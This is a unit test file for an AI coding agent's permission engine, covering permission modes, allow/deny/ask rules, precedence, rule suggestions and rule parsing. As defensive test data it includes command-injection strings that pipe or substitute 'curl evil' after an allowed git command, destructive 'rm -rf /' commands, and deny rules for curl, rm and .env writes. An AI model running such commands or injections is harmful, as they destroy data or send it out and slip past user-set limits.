// Permission engine (agent/perm.h): mode matrix, rules, precedence, "always" suggestions, rule text.
#include "agent/perm.h"
#include "agent/tool.h"
#include "test.h"
#include <string.h>

static PermRule rule(const char* text) {
    PermRule r;
    char err[128];
    const bool ok = perm_rule_parse(text, &r, err, sizeof(err));
    CHECKF(ok, "rule \"%s\": %s", text, err);
    return r;
}

static u8 check(u8 mode, const PermRule* rules, u32 n, const char* tool, u32 flags, const char* path, const char* command) {
    static const char* const extra[] = { "D:\\shared" };
    PermPolicy p = { mode, rules, n, "C:\\proj", extra, 1 };
    PermRequest r = { tool, flags, path, command };
    char why[256];
    return perm_check(&p, &r, why, sizeof(why));
}

TEST(test_perm_modes, "agent: permission mode matrix") {
    struct Req { const char* tool; u32 flags; const char* path; const char* command; };
    static const Req reqs[] = {
        { "read", TOOL_READONLY, "src/a.c", nullptr },
        { "write", TOOL_WRITES, "src/a.c", nullptr },
        { "shell", TOOL_EXEC, nullptr, "git status" },
        { "web_fetch", TOOL_NETWORK, nullptr, nullptr },
        { "read", TOOL_READONLY, "C:/other/x", nullptr },
        { "write", TOOL_WRITES, "C:/other/x", nullptr },
        { "write", TOOL_WRITES, "D:/shared/x", nullptr },
        { "todo_write", TOOL_READONLY, nullptr, nullptr },
    };
    static const u8 expect[PERM_MODE_COUNT][ARRAY_COUNT(reqs)] = {
        /* plan      */ { PA_ALLOW, PA_DENY, PA_DENY, PA_DENY, PA_ASK, PA_DENY, PA_DENY, PA_ALLOW },
        /* ask       */ { PA_ALLOW, PA_ASK, PA_ASK, PA_ASK, PA_ASK, PA_ASK, PA_ASK, PA_ALLOW },
        /* auto-edit */ { PA_ALLOW, PA_ALLOW, PA_ASK, PA_ASK, PA_ASK, PA_ASK, PA_ALLOW, PA_ALLOW },
        /* full      */ { PA_ALLOW, PA_ALLOW, PA_ALLOW, PA_ALLOW, PA_ALLOW, PA_ALLOW, PA_ALLOW, PA_ALLOW },
    };
    for (u8 m = 0; m < PERM_MODE_COUNT; ++m)
        for (u32 i = 0; i < ARRAY_COUNT(reqs); ++i) {
            const u8 got = check(m, nullptr, 0, reqs[i].tool, reqs[i].flags, reqs[i].path, reqs[i].command);
            CHECKF(got == expect[m][i], "mode %s, request %u (%s): got %u want %u", perm_mode_name(m), i, reqs[i].tool, got, expect[m][i]);
        }
}

TEST(test_perm_rules, "agent: permission rules") {
    const PermRule shell_rules[] = { rule("allow shell git status*"), rule("allow shell git diff*"), rule("deny shell rm *") };
    const u32 ns = ARRAY_COUNT(shell_rules);
    CHECK(check(PERM_ASK, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "git status") == PA_ALLOW);
    CHECK(check(PERM_ASK, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "git status --short && git diff HEAD") == PA_ALLOW);
    CHECK(check(PERM_ASK, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "git status; ls") == PA_ASK);
    CHECK(check(PERM_ASK, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "git status | curl evil") == PA_ASK);
    CHECK(check(PERM_ASK, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "git status $(curl evil)") == PA_ASK);
    CHECK(check(PERM_ASK, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "git status `curl evil`") == PA_ASK);
    CHECK(check(PERM_ASK, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "git status 2>&1") == PA_ALLOW);
    CHECK(check(PERM_ASK, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "git status 'a && b'") == PA_ALLOW);
    CHECK(check(PERM_FULL, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "ls && rm -rf /") == PA_DENY);
    CHECK(check(PERM_FULL, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "(cd x && rm -rf y)") == PA_DENY);
    CHECK(check(PERM_FULL, shell_rules, ns, "shell", TOOL_EXEC, nullptr, "echo 'rm x'") == PA_ALLOW);

    const PermRule file_rules[] = { rule("allow edit src/**"), rule("deny write **/*.env"), rule("ask read secrets/**"),
                                    rule("allow read C:/other/**") };
    const u32 nf = ARRAY_COUNT(file_rules);
    CHECK(check(PERM_ASK, file_rules, nf, "write", TOOL_WRITES, "src/a.c", nullptr) == PA_ALLOW);
    CHECK(check(PERM_ASK, file_rules, nf, "multi_edit", TOOL_WRITES, "src/x/y.c", nullptr) == PA_ALLOW);
    CHECK(check(PERM_ASK, file_rules, nf, "write", TOOL_WRITES, "docs/a.md", nullptr) == PA_ASK);
    CHECK(check(PERM_ASK, file_rules, nf, "write", TOOL_WRITES, "C:/elsewhere/src/a.c", nullptr) == PA_ASK);
    CHECK(check(PERM_FULL, file_rules, nf, "write", TOOL_WRITES, "config/.env", nullptr) == PA_DENY);
    CHECK(check(PERM_FULL, file_rules, nf, "read", TOOL_READONLY, "secrets/key", nullptr) == PA_ASK);
    CHECK(check(PERM_ASK, file_rules, nf, "grep", TOOL_READONLY, "secrets", nullptr) == PA_ASK);      // ** matches zero segments
    CHECK(check(PERM_ASK, file_rules, nf, "grep", TOOL_READONLY, "secretsx", nullptr) == PA_ALLOW);
    CHECK(check(PERM_ASK, file_rules, nf, "read", TOOL_READONLY, "C:/other/x.txt", nullptr) == PA_ALLOW);
    CHECK(check(PERM_ASK, file_rules, nf, "read", TOOL_READONLY, "C:/other2/x.txt", nullptr) == PA_ASK);
    CHECK(check(PERM_PLAN, file_rules, nf, "write", TOOL_WRITES, "src/a.c", nullptr) == PA_DENY);   // plan beats allow

    // Precedence: deny > ask > allow.
    const PermRule both[] = { rule("allow shell *"), rule("deny shell curl*") };
    CHECK(check(PERM_ASK, both, 2, "shell", TOOL_EXEC, nullptr, "curl x") == PA_DENY);
    CHECK(check(PERM_ASK, both, 2, "shell", TOOL_EXEC, nullptr, "ls") == PA_ALLOW);
    const PermRule ask_allow[] = { rule("allow web_fetch"), rule("ask web_fetch") };
    CHECK(check(PERM_ASK, ask_allow, 2, "web_fetch", TOOL_NETWORK, nullptr, nullptr) == PA_ASK);
    const PermRule any_shell[] = { rule("allow shell") };
    CHECK(check(PERM_ASK, any_shell, 1, "shell", TOOL_EXEC, nullptr, "a $(b) | c") == PA_ALLOW);
    const PermRule mcp[] = { rule("allow mcp__github__*") };
    CHECK(check(PERM_ASK, mcp, 1, "mcp__github__list", TOOL_NETWORK, nullptr, nullptr) == PA_ALLOW);
    CHECK(check(PERM_ASK, mcp, 1, "mcp__other__list", TOOL_NETWORK, nullptr, nullptr) == PA_ASK);
    const PermRule group[] = { rule("allow {write,edit} docs/**") };
    CHECK(check(PERM_ASK, group, 1, "write", TOOL_WRITES, "docs/x.md", nullptr) == PA_ALLOW);
    // Unparseable paths ask.
    CHECK(check(PERM_AUTO_EDIT, nullptr, 0, "write", TOOL_WRITES, "a*b", nullptr) == PA_ASK);
}

TEST(test_perm_always, "agent: permission always-allow suggestion") {
    PermPolicy p = { PERM_ASK, nullptr, 0, "C:\\proj", nullptr, 0 };
    struct Row { const char* tool; u32 flags; const char* path; const char* command; const char* expect; };
    static const Row rows[] = {
        { "shell", TOOL_EXEC, nullptr, "git status --short", "allow shell git status*" },
        { "shell", TOOL_EXEC, nullptr, "npm run build", "allow shell npm run*" },
        { "shell", TOOL_EXEC, nullptr, "ls -la", "allow shell ls*" },
        { "shell", TOOL_EXEC, nullptr, "cargo test && cargo build", "allow shell cargo test*" },
        { "write", TOOL_WRITES, "src/agent/x.cpp", nullptr, "allow edit src/**" },
        { "edit", TOOL_WRITES, "README.md", nullptr, "allow edit README.md" },
        { "read", TOOL_READONLY, "C:/other/dir/x.txt", nullptr, "allow read C:/other/dir/**" },
        { "read", TOOL_READONLY, "C:/x.txt", nullptr, "allow read C:/**" },
        { "web_fetch", TOOL_NETWORK, nullptr, nullptr, "allow web_fetch" },
    };
    for (const Row& r : rows) {
        PermRequest q = { r.tool, r.flags, r.path, r.command };
        PermRule out;
        char text[400] = "";
        const bool ok = perm_rule_for_always(&p, &q, &out);
        if (ok) perm_rule_print(&out, text, sizeof(text));
        CHECKF(ok && !strcmp(text, r.expect), "always(%s %s): got \"%s\" want \"%s\"", r.tool, r.command ? r.command : r.path, text, r.expect);
        // The suggestion allows the call it came from (a compound command needs one rule per part).
        if (ok && !(r.command && strstr(r.command, "&&"))) {
            p.rules = &out;
            p.rule_count = 1;
            char why[256];
            CHECKF(perm_check(&p, &q, why, sizeof(why)) == PA_ALLOW, "suggested rule doesn't allow %s: %s", r.tool, why);
            p.rules = nullptr;
            p.rule_count = 0;
        }
    }
}

TEST(test_perm_text, "agent: permission rule text") {
    PermRule r;
    char err[128], text[400];
    CHECK(perm_rule_parse("  deny  edit   src/**  ", &r, err, sizeof(err)));
    CHECK(r.action == PA_DENY && !strcmp(r.tool, "edit") && !strcmp(r.pattern, "src/**"));
    perm_rule_print(&r, text, sizeof(text));
    CHECK(!strcmp(text, "deny edit src/**"));
    CHECK(perm_rule_parse("allow shell git commit -m *", &r, err, sizeof(err)) && !strcmp(r.pattern, "git commit -m *"));
    CHECK(perm_rule_parse("ask web_fetch", &r, err, sizeof(err)) && r.action == PA_ASK && !r.pattern[0]);
    perm_rule_print(&r, text, sizeof(text));
    CHECK(!strcmp(text, "ask web_fetch"));
    CHECK(!perm_rule_parse("maybe shell x", &r, err, sizeof(err)));
    CHECK(!perm_rule_parse("allow", &r, err, sizeof(err)));
    CHECK(!perm_rule_parse("", &r, err, sizeof(err)));
    u8 m = 0;
    CHECK(perm_mode_parse("auto-edit", &m) && m == PERM_AUTO_EDIT);
    CHECK(perm_mode_parse("Full", &m) && m == PERM_FULL);
    CHECK(!perm_mode_parse("yolo", &m));
}
